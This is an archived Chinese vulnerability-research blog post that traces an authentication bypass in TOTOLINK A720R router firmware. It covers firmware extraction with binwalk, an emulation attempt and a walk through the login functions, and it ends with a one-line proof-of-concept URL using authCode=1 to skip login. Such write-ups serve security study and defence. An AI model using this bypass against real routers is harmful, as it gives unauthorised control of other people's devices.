---
title: TOTOLINK未授权访问漏洞分析
author: Berial
blog_name: Berial's Blog
blog_url: https://berial.cn/
source_url: https://berial.cn/posts/TOTOLINK%E6%9C%AA%E6%8E%88%E6%9D%83%E8%AE%BF%E9%97%AE%E6%BC%8F%E6%B4%9E%E5%88%86%E6%9E%90.html
published_at: '2025-04-01'
archived_at: '2027-01-01'
category: 04-vuln-research
tags:
- Hexo Theme Redefine
- IOT
- CVE
- TOTOLINK
summary: Berial's Blog Of Pwn.
license: 版权归原作者所有
content_hash: sha256:9d3f280ea45ae41b2983109b72d54555dd99bbf14247ef41cf78982d7e926a84
---

> **原文标题**：TOTOLINK未授权访问漏洞分析
> **作者 / 博客**：Berial（[Berial's Blog](https://berial.cn/)）
> **原文链接**：<https://berial.cn/posts/TOTOLINK%E6%9C%AA%E6%8E%88%E6%9D%83%E8%AE%BF%E9%97%AE%E6%BC%8F%E6%B4%9E%E5%88%86%E6%9E%90.html>
> **发布日期**：2025-04-01 ｜ **归档日期**：2027-01-01
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

# 固件下载

[A720R AC1200 無線路由器｜TOTOLINK 台灣](https://totolink.tw/support_view/A720R)

# 固件解压及模拟

```iseeu
binwalk -Me TOTOLINK_A720R_V4.1.5cu.521_B20210224_ALL.web
```

![image-20250401160426625](https://berial123.oss-cn-beijing.aliyuncs.com/undefinedimage-20250401160426625.png)

image-20250401160426625

找到web服务是`lighttpd`

先用户级模拟试下

![image-20250401163143467](https://berial123.oss-cn-beijing.aliyuncs.com/undefinedimage-20250401163143467.png)

image-20250401163143467

发现需要config，在`lighttp/lighttpd.conf`；

# 系统模拟

```iseeu
lighttpd -f /lighttp/lighttpd.conf -m /lighttp/lib/
```

![image-20250401170025324](https://berial123.oss-cn-beijing.aliyuncs.com/undefinedimage-20250401170025324.png)

image-20250401170025324

页面没出来。。。。。。

# 固件分析

搜索有关login的函数

![image-20250401170412947](https://berial123.oss-cn-beijing.aliyuncs.com/undefinedimage-20250401170412947.png)

image-20250401170412947

跟进`userloginAuth`函数

![image-20250401170434144](https://berial123.oss-cn-beijing.aliyuncs.com/undefinedimage-20250401170434144.png)

image-20250401170434144

继续去`From_Login`

![image-20250401170520229](https://berial123.oss-cn-beijing.aliyuncs.com/undefinedimage-20250401170520229.png)

image-20250401170520229

可以看到当参数名字是`authCode`时，给v6赋值为1的时候

![image-20250401171811710](https://berial123.oss-cn-beijing.aliyuncs.com/undefinedimage-20250401171811710.png)

image-20250401171811710

然后就会进入这个判断；

# POC

```iseeu
http://192.168.0.6/fromLoginAuth.htm?authCode=1&action=login
```
